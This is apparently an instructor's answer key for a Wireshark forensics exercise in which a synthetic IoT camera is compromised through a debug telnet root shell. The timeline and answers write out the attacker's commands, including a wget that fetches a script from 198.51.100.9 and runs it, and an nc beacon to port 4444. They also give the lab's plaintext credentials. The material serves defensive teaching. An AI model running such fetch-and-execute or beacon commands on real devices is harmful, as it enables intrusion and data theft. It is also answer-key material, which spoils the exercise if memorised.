# Solution and Instructor Notes

Spoilers for [the exercise](../README.md).

| File | Purpose |
| --- | --- |
| `make_capture.py` | Builds `../bench3-mirror.pcapng` (needs scapy, Pillow, and Wireshark's `editcap`) |
| `capture_tls.py` | Records the real TLS 1.3 session in the capture (Linux, root) |
| `source/` | That recording and its key log; the key log isn't in the capture |

## Devices

| MAC (manufacturer) | IP | What it is |
| --- | --- | --- |
| `02:00:5e:10:04:17` | 192.168.50.23 | The ExampleCam200 camera (hostname `ec200`, vendor class `examplecam200`) |
| `02:00:5e:10:00:01` | 192.168.50.1 | Bench router: DHCP, DNS, NTP, and the way out |
| `8c:16:45:57:a3:e1` (LCFC, a Lenovo laptop) | 192.168.50.5 | The technician's laptop from pcapng-anatomy |
| `dc:a6:32:4e:91:0c` (Raspberry Pi Trading) | 192.168.50.77 | A Raspberry Pi nobody mentioned: the unknown device |

The `02:` MAC addresses are locally administered, so they have no manufacturer.

## Timeline

Times are seconds from the first packet (2025-11-20 14:20:03 UTC).

| Time | Frame | What happens |
| --- | --- | --- |
| 0.000 | 1 | Camera's DHCP Discover; it gets 192.168.50.23 |
| 0.12 | | Gratuitous ARP, ARP for the gateway |
| 0.49 | | NTP request to 192.168.50.1 |
| 0.802 | 10 | DNS: `cloud.examplecam.example` → 203.0.113.50 |
| 0.853 | 16 | HTTPS to the cloud (TLS 1.3, SNI `cloud.examplecam.example`) |
| 1.695 | 36 | MQTT CONNECT to 203.0.113.51:1883 (after DNS for `mqtt.examplecam.example`) |
| 2.706 | 46 | Two SSDP NOTIFY announcements |
| 11.63 | | First MQTT telemetry; then every ~10 s |
| 14.784 | 59 | Laptop POSTs the web login: `user=admin&pass=examplecam123` |
| 15.206 | 63 | Laptop downloads `/snapshot.jpg` |
| 19.652 | 98 | RTSP PLAY; RTP video from 19.655 to 20.477 |
| 20.888 | 177 | RTSP TEARDOWN |
| 30.858 | | Broker sends `{"cmd": "set_interval", "value": 10}` on the `cmd` topic |
| 45.008 | 194 | **Raspberry Pi connects to the camera's port 2323** |
| 45.017 | | BusyBox root shell, no login |
| 48.1–54.5 | | `id`, `uname -a`, `cat /etc/examplecam/device.conf` |
| 60.729 | | `wget -q -O /tmp/.u http://198.51.100.9/u.sh` |
| 60.796 | 224 | Camera fetches `/u.sh` from 198.51.100.9 |
| 63.852 | | `sh /tmp/.u &` |
| 63.906 | | **First heartbeat** to 198.51.100.9:4444; then 73.95, 83.98, 93.99 |
| 65.560 | 251 | The Pi exits; the camera closes the session |
| 94.150 | 283 | End of capture |

## Answers

1. Ethernet, ARP, DHCP, NTP, DNS, SSDP, TLS, MQTT, HTTP, RTSP, RTP, and
   undecoded TCP data (ports 2323 and 4444). Only TLS is encrypted; everything
   else, including MQTT, HTTP, RTSP, telnet, and the video, is in the clear.
2. Four: see **Devices** above. The Raspberry Pi at 192.168.50.77 has no
   explanation: it isn't the camera, the router, or the technician's laptop.
3. 203.0.113.50:443 (the cloud, HTTPS), 203.0.113.51:1883 (the MQTT broker),
   and **198.51.100.9** on ports **80** and **4444**, which the camera has
   no reason to contact. The first two match names the camera looked up in
   DNS; 198.51.100.9 was never looked up.
4. Hostname `ec200` (option 12), vendor class `examplecam200` (option 60),
   and its MAC as client ID. It's given 192.168.50.23/24, router, DNS, and NTP
   all at 192.168.50.1, domain `lab.internal`, and a 24-hour lease.
5. DNS for `cloud.examplecam.example` (203.0.113.50) and `mqtt.examplecam.example`
   (203.0.113.51). The HTTPS session is TLS 1.3 with SNI
   `cloud.examplecam.example`; it's short, with one small request and one small
   reply, which fits a check-in. (It's a firmware update check; the key log
   is in `source/` if you want to show it decrypted.)
6. That it's a UPnP root device, its description URL
   (`http://192.168.50.23:80/description.xml`), its model and firmware in
   the `SERVER` header (`ExampleCam200/1.4.2`), and a UUID: to the
   239.255.255.250 multicast group, so to anything on the network listening.
7. Client ID `EC2-78578` (the serial number), username `ec200`, password
   `examplecam123`. It publishes `examplecam/EC2-78578/status` (`online`,
   retained) and `examplecam/EC2-78578/telemetry` (uptime, temperature, whether
   the stream is on, firmware, Wi-Fi signal) about every 10 s, and subscribes
   to `examplecam/EC2-78578/cmd`. The broker sends `{"cmd": "set_interval",
   "value": 10}` on that topic. With the same credentials, anyone could
   connect to the broker, read every camera's telemetry, and **publish
   commands** to this camera's `cmd` topic.
8. An HTML form POST over plain HTTP: `user=admin&pass=examplecam123`, readable
   by anything on the path. The camera answers with a session cookie in
   `Set-Cookie`, which is just as reusable. Export Objects recovers the login
   page, the form data, `snapshot.jpg` (a 640×360 frame of the bench with the
   camera's serial and a timestamp), and `u.sh`.
9. HTTP-style Basic authentication in the RTSP DESCRIBE, SETUP, PLAY, and
   TEARDOWN requests: `YWRtaW46YmVuY2hjYW0xMjM=` is Base64 for
   `admin:examplecam123`. The video is RTP over UDP, from the camera's port 5004
   to the laptop's 50000, set up by the RTSP SETUP; it ran for about 0.8 s
   (frames 102–176), and the player sent TEARDOWN at 20.9 s.
10. Seven frames: the MQTT CONNECT (frame 36), the HTTP form POST (59), four
    RTSP requests with Basic auth (90, 94, 98, 177), and the telnet session
    printing `device.conf` (215). Four protocols, one password: the web
    admin password is also the MQTT password. The filter
    `frame contains "examplecam123" || frame contains "YWRtaW46YmVuY2hjYW0xMjM="`
    finds them all.
11. A root shell. It's the `telnetd -p 2323 -l /bin/sh` line in the
    camera's startup script (see [firmware-carving](../../firmware-carving/)),
    marked "TODO: remove before release". The Raspberry Pi (192.168.50.77)
    connected at 45.0 s, got `/ # ` with no login, and ran `id` (root),
    `uname -a`, `cat /etc/examplecam/device.conf` (which shows the admin password
    and the cloud API key), `wget -q -O /tmp/.u http://198.51.100.9/u.sh`,
    `sh /tmp/.u &`, and `exit`.
12. `u.sh` from `http://198.51.100.9/u.sh`, fetched by the camera itself
    (frame 224). It's labeled a training stand-in: it writes a marker file and
    loops forever sending `EC2-78578 <version> up` to 198.51.100.9:4444 with
    `nc`, every 10 seconds. A real attacker's script would be where that
    stand-in is.
13. A new short TCP connection to 198.51.100.9:4444 every ~10 s (63.9, 74.0,
    84.0, 94.0), each sending one line, `EC2-78578 1.4.2 up`, then closing.
    Regular, small, outbound connections to one outside address that wasn't
    resolved through DNS: a classic beacon. At scale, look for connections
    with very regular intervals, small and similar sizes, and destinations
    that don't appear in DNS logs; Conversations sorted by address, or I/O
    Graphs filtered by destination, show it here.
14. Timeline: above. The chain: a debug root shell left in production
    firmware (telnetd on 2323 with no login), reachable from the whole bench
    network; plain-text protocols carrying a password that's the same
    everywhere; and nothing stopping the camera from reaching arbitrary
    outside addresses. Next steps: isolate the camera; find and examine the
    Raspberry Pi (who owns it, and how it got there); block 198.51.100.9 and
    look for other devices talking to it; reflash or rebuild the camera;
    rotate the admin password, the MQTT credentials, and the cloud API key
    (the last one was revoked in pcapng-anatomy, possibly for this reason);
    and ask the vendor for firmware without the telnet backdoor, with TLS
    for MQTT and the web interface. On the network side, keep cameras on
    their own segment, allow outbound only to the vendor's servers, and alert
    on port 2323.

## Rebuilding

```
python make_capture.py          # needs scapy, Pillow, and editcap from Wireshark
sudo python capture_tls.py      # only to record a new HTTPS session (Linux)
```

Every conversation is built by a function in `make_capture.py` (`web_ui`,
`rtsp`, `telnet`, `beacons`, ...), with its timing set in `main()`. To make
a variant, change the passwords, the commands in `telnet()`, the outside
address, or the beacon interval.

## What was tested

Built and checked with Wireshark 4.2.2's `tshark`: no expert warnings; the
protocol hierarchy, endpoints (with manufacturer names), DHCP, MQTT, and SNI
fields above; `--export-objects http`; Decode As telnet on port 2323 and
Follow TCP Stream; and the beacon times. Wireshark's **Tools → Credentials**
finds nothing in this capture: it doesn't cover HTML form logins, MQTT, or
RTSP, which is a useful point to make in class. The Wireshark GUI steps
haven't been run here.
